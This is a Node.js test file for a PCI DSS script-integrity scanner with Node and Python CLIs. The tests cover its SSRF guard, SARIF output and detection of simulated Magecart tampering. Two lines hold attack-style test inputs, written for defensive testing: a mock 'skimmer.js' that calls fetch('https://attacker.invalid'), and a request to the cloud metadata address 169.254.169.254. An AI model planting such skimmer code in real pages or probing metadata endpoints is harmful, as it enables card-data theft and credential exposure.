import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const CLI_BIN = path.resolve(__dirname, "../bin/pci643.mjs");
const PY_ROOT = path.resolve(__dirname, "../python");
const ACTION_YML = path.resolve(__dirname, "../action.yml");

function execAsync(cmd, args, env = process.env) {
  return new Promise((resolve) => {
    execFile(cmd, args, { encoding: "utf8", env }, (err, stdout, stderr) => {
      resolve({
        status: err ? (typeof err.code === "number" ? err.code : 1) : 0,
        stdout: stdout ?? "",
        stderr: stderr ?? "",
      });
    });
  });
}

function runNodeCli(args, extraEnv = {}) {
  return execAsync(process.execPath, [CLI_BIN, ...args], { ...process.env, ...extraEnv });
}

function runPyCli(args, extraEnv = {}) {
  return execAsync("python3", ["-B", "-m", "pci643", ...args], {
    ...process.env,
    PYTHONPATH: PY_ROOT,
    PYTHONDONTWRITEBYTECODE: "1",
    ...extraEnv,
  });
}

function assertValidSarif210(sarif, { minResults = 0 } = {}) {
  assert.equal(sarif.$schema, "https://json.schemastore.org/sarif-2.1.0.json");
  assert.equal(sarif.version, "2.1.0");
  assert.ok(Array.isArray(sarif.runs) && sarif.runs.length === 1);
  const run = sarif.runs[0];
  assert.equal(run.tool.driver.name, "PCI643 Guard");
  assert.ok(Array.isArray(run.tool.driver.rules) && run.tool.driver.rules.length >= 10);
  const ruleIds = new Set(run.tool.driver.rules.map((r) => r.id));
  assert.ok(ruleIds.has("PCI-DSS-6.4.3-UNAUTHORIZED-SCRIPT-ADDED"));
  assert.ok(ruleIds.has("PCI-DSS-11.6.1-SCRIPT-HASH-MODIFIED"));
  assert.ok(ruleIds.has("PCI-DSS-11.6.1-SECURITY-HEADER-REMOVED"));
  assert.ok(Array.isArray(run.results) && run.results.length >= minResults);
  for (const r of run.results) {
    assert.ok(ruleIds.has(r.ruleId), `Unknown SARIF ruleId: ${r.ruleId}`);
    assert.ok(["error", "warning", "note"].includes(r.level), `Invalid SARIF level: ${r.level}`);
    assert.ok(typeof r.message?.text === "string" && r.message.text.length > 5);
    assert.ok(Array.isArray(r.locations) && r.locations.length >= 1);
    const uri = r.locations[0].physicalLocation?.artifactLocation?.uri;
    assert.ok(typeof uri === "string" && uri.length > 0 && !uri.startsWith("/") && !uri.startsWith("http"));
    assert.ok(r.partialFingerprints?.primaryLocationLineHash);
  }
}

test("CLI SSRF guard blocks 169.254.169.254 by default (exit 2)", async () => {
  const res = await runNodeCli(["scan", "--url", "http://169.254.169.254/latest/meta-data/"]);
  assert.equal(res.status, 2);
  assert.match(res.stderr, /Blocked private IP/i);

  const pyRes = await runPyCli(["scan", "--url", "http://169.254.169.254/latest/meta-data/"]);
  assert.equal(pyRes.status, 2);
  assert.match(pyRes.stderr, /Blocked private/i);
});

test("action.yml satisfies GitHub Marketplace caps and wires SARIF 2.1.0 upload", () => {
  const text = fs.readFileSync(ACTION_YML, "utf8");
  const nameMatch = text.match(/^name:\s*"([^"]+)"/m);
  const descMatch = text.match(/^description:\s*"([^"]+)"/m);
  assert.ok(nameMatch && nameMatch[1].length <= 100);
  assert.ok(descMatch && descMatch[1].length <= 125, `description length=${descMatch?.[1].length}`);
  assert.match(text, /sarif-file:/);
  assert.match(text, /upload-sarif:/);
  assert.match(text, /github\/codeql-action\/upload-sarif@v3/);
});

test("Node & Python CLIs produce identical SHA-256 baseline fingerprints, valid SARIF 2.1.0 & rich step summary", async () => {
  let tampered = false;
  const server = http.createServer((req, res) => {
    if (req.url === "/app.js") {
      res.writeHead(200, { "Content-Type": "application/javascript" });
      res.end(tampered ? "console.log('MUTATED-PAY');" : "console.log('CLEAN-PAY');");
      return;
    }
    if (req.url === "/skimmer.js") {
      res.writeHead(200, { "Content-Type": "application/javascript" });
      res.end("fetch('https://attacker.invalid');");
      return;
    }
    const headers = {
      "Content-Type": "text/html; charset=utf-8",
      "Strict-Transport-Security": "max-age=31536000",
      "X-Frame-Options": "DENY",
      "X-Content-Type-Options": "nosniff",
    };
    if (!tampered) {
      headers["Content-Security-Policy"] = "default-src 'self'; script-src 'self'";
    }
    res.writeHead(200, headers);
    res.end(`<!doctype html><html><head>
      <script src="/app.js"></script>
      ${tampered ? '<script src="/skimmer.js"></script>' : ""}
      <script>window.__BOOT__ = { ok: true };</script>
    </head><body>Checkout</body></html>`);
  });

  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();
  const baseUrl = `http://127.0.0.1:${port}/checkout`;
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "pci643-test-"));
  const nodeBaseFile = path.join(tmpDir, "node-baseline.json");
  const nodeCsvFile = path.join(tmpDir, "inventory.csv");
  const pyBaseFile = path.join(tmpDir, "py-baseline.json");
  const nodeScanSarif = path.join(tmpDir, "node-scan.sarif");
  const nodeTamperSarif = path.join(tmpDir, "node-tamper.sarif");
  const pyTamperSarif = path.join(tmpDir, "py-tamper.sarif");
  const ghOutFile = path.join(tmpDir, "github-output.txt");
  const ghSummaryFile = path.join(tmpDir, "github-summary.md");

  try {
    // 1. Init baseline with Node CLI + CSV + SARIF
    const initNode = await runNodeCli([
      "init",
      "--url",
      baseUrl,
      "--out",
      nodeBaseFile,
      "--csv",
      nodeCsvFile,
      "--sarif",
      nodeScanSarif,
      "--allow-localhost",
    ]);
    assert.equal(initNode.status, 0, initNode.stderr);
    const nodeSnap = JSON.parse(fs.readFileSync(nodeBaseFile, "utf8"));
    assert.equal(nodeSnap.schemaVersion, "pci643-baseline/v1");
    assert.match(nodeSnap.baselineFingerprint, /^sha256:[0-9a-f]{64}$/);
    assert.ok(fs.readFileSync(nodeCsvFile, "utf8").includes("Business Justification (Req 6.4.3)"));
    assertValidSarif210(JSON.parse(fs.readFileSync(nodeScanSarif, "utf8")));

    // 2. Init baseline with Python CLI — MUST match Node.js SHA-256 baselineFingerprint byte-for-byte!
    const initPy = await runPyCli(["init", "--url", baseUrl, "--out", pyBaseFile, "--allow-localhost"]);
    assert.equal(initPy.status, 0, initPy.stderr);
    const pySnap = JSON.parse(fs.readFileSync(pyBaseFile, "utf8"));
    assert.equal(pySnap.scriptsFingerprint, nodeSnap.scriptsFingerprint);
    assert.equal(pySnap.headersFingerprint, nodeSnap.headersFingerprint);
    assert.equal(pySnap.baselineFingerprint, nodeSnap.baselineFingerprint);

    // 3. Clean check -> PASS (exit 0) for both CLIs
    const cleanNode = await runNodeCli(["check", "--url", baseUrl, "--baseline", nodeBaseFile, "--allow-localhost", "--json"]);
    assert.equal(cleanNode.status, 0);
    assert.equal(JSON.parse(cleanNode.stdout).verdict, "PASS");

    const cleanPy = await runPyCli(["check", "--url", baseUrl, "--baseline", nodeBaseFile, "--allow-localhost", "--json"]);
    assert.equal(cleanPy.status, 0);
    assert.equal(JSON.parse(cleanPy.stdout).verdict, "PASS");

    // 4. Simulate live Magecart attack (mutate script + inject rogue script + strip CSP) -> exit 1 + valid SARIF 2.1.0 + Step Summary!
    tampered = true;
    const failNode = await runNodeCli(
      ["check", "--url", baseUrl, "--baseline", nodeBaseFile, "--sarif", nodeTamperSarif, "--allow-localhost", "--json"],
      { GITHUB_OUTPUT: ghOutFile, GITHUB_STEP_SUMMARY: ghSummaryFile }
    );
    assert.equal(failNode.status, 1);
    const nodeDiff = JSON.parse(failNode.stdout);
    assert.equal(nodeDiff.verdict, "TAMPER_DETECTED");
    assert.ok(nodeDiff.changes.some((c) => c.code === "UNAUTHORIZED_SCRIPT_ADDED"));
    assert.ok(nodeDiff.changes.some((c) => c.code === "SCRIPT_HASH_MODIFIED"));
    assert.ok(nodeDiff.changes.some((c) => c.code === "SECURITY_HEADER_REMOVED"));

    const nodeSarif = JSON.parse(fs.readFileSync(nodeTamperSarif, "utf8"));
    assertValidSarif210(nodeSarif, { minResults: 3 });
    const nodeRuleIds = nodeSarif.runs[0].results.map((r) => r.ruleId).sort();
    assert.ok(nodeRuleIds.includes("PCI-DSS-6.4.3-UNAUTHORIZED-SCRIPT-ADDED"));
    assert.ok(nodeRuleIds.includes("PCI-DSS-11.6.1-SCRIPT-HASH-MODIFIED"));
    assert.ok(nodeRuleIds.includes("PCI-DSS-11.6.1-SECURITY-HEADER-REMOVED"));

    const ghOut = fs.readFileSync(ghOutFile, "utf8");
    assert.match(ghOut, /verdict=TAMPER_DETECTED/);
    assert.match(ghOut, /sarif-file=.*node-tamper\.sarif/);
    const ghSummary = fs.readFileSync(ghSummaryFile, "utf8");
    assert.match(ghSummary, /\| Severity \| Req \| SARIF Rule \| Change Code \| Subject \| Summary \|/);
    assert.match(ghSummary, /PCI-DSS-6\.4\.3-UNAUTHORIZED-SCRIPT-ADDED/);
    assert.match(ghSummary, /https:\/\/pci643\.cuhuuhoang\.com\/api\/badge\.svg\?url=/);
    assert.match(ghSummary, /5-Folder QSA Audit Binder/);
    assert.match(ghSummary, /\$149/);

    // Python CLI emits matching SARIF 2.1.0 rule IDs!
    const failPy = await runPyCli([
      "check",
      "--url",
      baseUrl,
      "--baseline",
      nodeBaseFile,
      "--sarif",
      pyTamperSarif,
      "--allow-localhost",
      "--json",
    ]);
    assert.equal(failPy.status, 1);
    const pyDiff = JSON.parse(failPy.stdout);
    assert.equal(pyDiff.verdict, "TAMPER_DETECTED");
    const pySarif = JSON.parse(fs.readFileSync(pyTamperSarif, "utf8"));
    assertValidSarif210(pySarif, { minResults: 3 });
    const pyRuleIds = pySarif.runs[0].results.map((r) => r.ruleId).sort();
    assert.deepEqual(pyRuleIds, nodeRuleIds);
  } finally {
    server.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
